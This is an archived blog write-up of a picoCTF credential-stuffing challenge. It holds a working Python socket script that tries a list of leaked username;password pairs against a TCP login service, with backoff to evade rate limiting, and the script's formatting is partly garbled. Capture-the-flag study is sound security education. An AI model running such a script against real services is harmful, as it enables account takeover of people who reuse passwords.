# Credential Stuffing picoCTF Writeup

- **Source URL:** https://medium.com/@may.hack/credential-stuffing-picoctf-writeup-b6f74dfffe43?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20260511024411/https://medium.com/@may.hack/credential-stuffing-picoctf-writeup-b6f74dfffe43
- **Fetched:** 2026-12-12
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/13450 (id 13450)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# Credential Stuffing picoCTF Writeup

## Challenge Description

Connection:

`nc crystal-peak.picoctf.net 54159`
## Understanding the Core Concept

## 🔹 What is Credential Stuffing?

Credential stuffing is:

👉 Trying leaked credentials from one breach on another service

Why it works:

- Users reuse passwords
- No additional protection (like MFA)

## 🔹 Why Automation is Needed?

- 1000+ credentials
- Manual login = impossible

👉 We automate using Python

## 🔹 Service Behavior

From manual testing:

`nc crystal-peak.picoctf.net 54159`
## Output:

```
Username:
Password:
```
👉 Important:

- Raw TCP service (not HTTP)
- Each attempt requires a **new connection**

## Step-by-Step Exploitation

## Step 1 — Prepare Credentials

Format:

`username;password`
Example:

```
rora;winner1
birendra;rumble
khalid;sting
```
## Step 2 — Create Exploit Script

`nano exploit.py`
Paste:

```
import socket
import time
```
HOST = 'crystal-peak.picoctf.net'

PORT = 54159with open('credentials.txt', 'r') as f:

lines = f.read().splitlines()creds = \[\]

for line in lines:

if ';' in line:

user, pwd = line.split(';', 1)

creds.append((user, pwd))print(f"\[\*\] Loaded {len(creds)} credentials")def recv\_until(s, keyword, timeout=5):

s.settimeout(timeout)

data = b""

try:

while keyword.encode() not in data:

chunk = s.recv(1024)

if not chunk:

break

data += chunk

except socket.timeout:

pass

return data.decode(errors='ignore')consecutive\_failures = 0

i = 0while i \< len(creds):

user, pwd = creds\[i\] try:

s = socket.socket(socket.AF\_INET, socket.SOCK\_STREAM)

s.connect((HOST, PORT)) recv\_until(s, 'Username:')

s.sendall((user + '\n').encode()) recv\_until(s, 'Password:')

s.sendall((pwd + '\n').encode()) response = recv\_until(s, '\n', timeout=3)

s.close() if 'picoCTF' in response:

print(f"\n\[!!!\] FLAG FOUND with {user}:{pwd}")

print(response)

break consecutive\_failures = 0

i += 1 if i % 50 == 0:

print(f"\[\*\] Tried {i}/{len(creds)}...") except Exception as e:

consecutive\_failures += 1

print(f"\[!\] Error at {i} ({user}): {e}") if consecutive\_failures >= 3:

print("\[\*\] Rate limited — backing off 30 seconds...")

time.sleep(30)

consecutive\_failures = 0

else:

time.sleep(1)

## Step 3 — Run Script

`python3 exploit.py`
## Step 4 — Output

```
[*] Loaded 1500 credentials
[*] Tried 50/1500...
[*] Tried 100/1500...
...
```
```
[!!!] FLAG FOUND with username:password
picoCTF{cr3d_stUff1ng_...}
```
🎉 **FLAG CAPTURED**

## Script Explanation (Important)

## 🔹 `socket.connect()`

Creates a new TCP connection for each attempt

## 🔹 `recv_until()`

Waits until server sends:

- `"Username:"`
- `"Password:"`

👉 Ensures correct timing

## 🔹 Credential Loop

`for user, pwd in creds:`
👉 Tries each credential pair

## 🔹 Rate Limit Handling

```
if consecutive_failures >= 3:
    time.sleep(30)
```
👉 If too many failures:

- Pause
- Retry later

## 🔹 Flag Detection

`if 'picoCTF' in response:`
👉 Stops when flag is found

## Why This Works

- Users reuse passwords
- No strong rate limiting
- Script handles:
- Automation
- Timing
- Backoff

👉 Real-world attack scenario

## Attack Summary

1. Analyze login service
2. Load credential dump
3. Automate login attempts
4. Handle rate limiting
5. Detect successful login
6. Retrieve flag

## Key Learnings

- Credential reuse is dangerous
- Automation is essential in attacks
- Rate limiting must be properly enforced
- TCP services require custom scripting
- Backoff logic improves success rate

## Conclusion

This challenge demonstrates a real-world vulnerability:

👉 **Password reuse + weak protections = account compromise**

Even large systems can be broken if:

- Users reuse credentials
- Proper defenses are missing

## 📬 Stay Connected

If you found this helpful and want to learn more about **web security, hands-on labs**, feel free to follow me for upcoming posts.

✍️ Follow me for more cybersecurity write-ups

🔗 **LinkedIn** — [codermayank](https://www.linkedin.com/in/codermayank/)

📸 **Instagram** — [@mayhack\_](http://instagram.com/mayhack_)

Tags: #BugBounty #EthicalHacking #ChatGPT #CyberSecurity #AIforSecurity #PenetrationTesting #HackerOne #Bugcrowd #WebSecurity #InfoSec
